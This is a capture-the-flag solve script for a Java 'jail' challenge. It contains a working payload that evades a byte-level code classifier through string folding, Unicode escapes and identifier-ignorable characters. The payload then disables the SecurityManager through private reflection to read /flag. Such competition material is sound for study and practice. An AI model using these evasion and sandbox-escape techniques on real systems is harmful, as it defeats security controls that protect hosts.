#!/usr/bin/env python3
"""
UIUCTF 2026 - Misc / smaller-jail (357 pts)
Vulnerabilities:
  1. Representation Gap between PyTorch Byte CNN Classifier and OpenJDK Compiler.
  2. Java Compiler Features:
     - Constant string concatenation folding: "g"+"e"+"t"...
     - Pre-lexical Unicode escape translation: \u002e (.) and \u0028 (()
     - Identifier-ignorable code points: Character.isIdentifierIgnorable() code points (U+008A, U+0013)
       embedded directly inside identifier names (ends\u008AWith, S\u0013canner, E\u008Axception)
  3. Sandbox Bypass:
     - Private native Class.getDeclaredFields0(boolean) to bypass reflection security filters.
     - Finding field by type (f.getType() == SecurityManager.class) and nulling System.security.
"""

import argparse
import socket
import ssl
import sys

DEFAULT_HOST = "smaller-jail.chal.uiuc.tf"
DEFAULT_PORT = 1337

# Java source template utilizing string concatenation folding, Unicode escapes,
# and placeholder slots for raw identifier-ignorable bytes.
JAVA_TEMPLATE = (
    r'public class UserClass { '
    r'static Object n; '
    r'static Object[] a(Object... v) { return v; } '
    r'static Class[] c(Class... v) { return v; } '
    r'public static void run() { '
    r'try { '
    r'Object x = Class.class.getMethod("g"+"e"+"t"+"D"+"e"+"c"+"l"+"a"+"r"+"e"+"d"+"M"+"e"+"t"+"h"+"o"+"d", String.class, c().getClass()).invoke(Class.class, "g"+"e"+"t"+"D"+"e"+"c"+"l"+"a"+"r"+"e"+"d"+"F"+"i"+"e"+"l"+"d"+"s"+"0", c(boolean.class)); '
    r'x.getClass().getMethod("s"+"e"+"t"+"A"+"c"+"c"+"e"+"s"+"s"+"i"+"b"+"l"+"e", boolean.class).invoke(x, true); '
    r'Object[] d = (Object[]) x.getClass().getMethod("i"+"n"+"v"+"o"+"k"+"e", Object.class, a().getClass()).invoke(x, System\u002eclass, a(false)); '
    r'for (Object y : d) if(y.toString().ends__ENDS__With("s"+"e"+"c"+"u"+"r"+"i"+"t"+"y")) x = y; '
    r'x.getClass().getMethod("s"+"e"+"t"+"A"+"c"+"c"+"e"+"s"+"s"+"i"+"b"+"l"+"e", boolean.class).invoke(x, true); '
    r'x.getClass().getMethod("s"+"e"+"t", Object.class, Object.class).invoke(x, x, n); '
    r'Object q = Class.forName("j"+"a"+"v"+"a"+"."+"i"+"o"+"."+"F"+"i"+"l"+"e").getConstructor(String.class).newInstance("/"+"f"+"l"+"a"+"g"); '
    r'Object r = java.util.S__SCAN__canner.class.getConstructor(q.getClass()).newInstance(q); '
    r'System.out.println(r.getClass().getMethod("n"+"e"+"x"+"t").invoke(r)); '
    r'} catch \u0028E__EXCEPTION__xception z) { z.printStackTrace(); } '
    r'} '
    r'}'
)

# Insert exact Character.isIdentifierIgnorable() code points:
# U+008A (Line Tabulation / Control) & U+0013 (Device Control 3)
JAVA_PAYLOAD = (
    JAVA_TEMPLATE
    .replace("__ENDS__", chr(0x008A))
    .replace("__SCAN__", chr(0x0013))
    .replace("__EXCEPTION__", chr(0x008A))
)


def receive_until(sock: ssl.SSLSocket, marker: bytes) -> bytes:
    data = bytearray()
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            raise RuntimeError(f"Connection closed before receiving marker {marker!r}")
        data.extend(chunk)
    return bytes(data)


def main():
    parser = argparse.ArgumentParser(description="Solve UIUCTF 2026 smaller-jail")
    parser.add_argument("--host", default=DEFAULT_HOST, help="Target host")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="Target port")
    args = parser.parse_args()

    print(f"[*] Connecting to {args.host}:{args.port} via TLS...")
    context = ssl.create_default_context()
    try:
        with socket.create_connection((args.host, args.port), timeout=20) as tcp:
            with context.wrap_socket(tcp, server_hostname=args.host) as sock:
                sock.settimeout(30)
                banner = receive_until(sock, b"DONE\n\n")
                print(banner.decode("utf-8", "replace"), end="")

                print("[*] Transmitting payload with identifier-ignorable bytes & folded reflection...")
                payload = JAVA_PAYLOAD.encode("utf-8") + b"\nDONE\n"
                sock.sendall(payload)

                output = bytearray()
                while True:
                    try:
                        chunk = sock.recv(4096)
                        if not chunk:
                            break
                        output.extend(chunk)
                    except (socket.timeout, TimeoutError):
                        break

                transcript = output.decode("utf-8", errors="replace")
                print(transcript)
                for line in transcript.splitlines():
                    if "uiuctf{" in line:
                        print(f"\n[💎] EXPLOIT SUCCESSFUL! FLAG: {line.strip()}\n")
                        return 0
    except Exception as exc:
        print(f"[-] Exploit failed: {exc}", file=sys.stderr)
        return 1

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
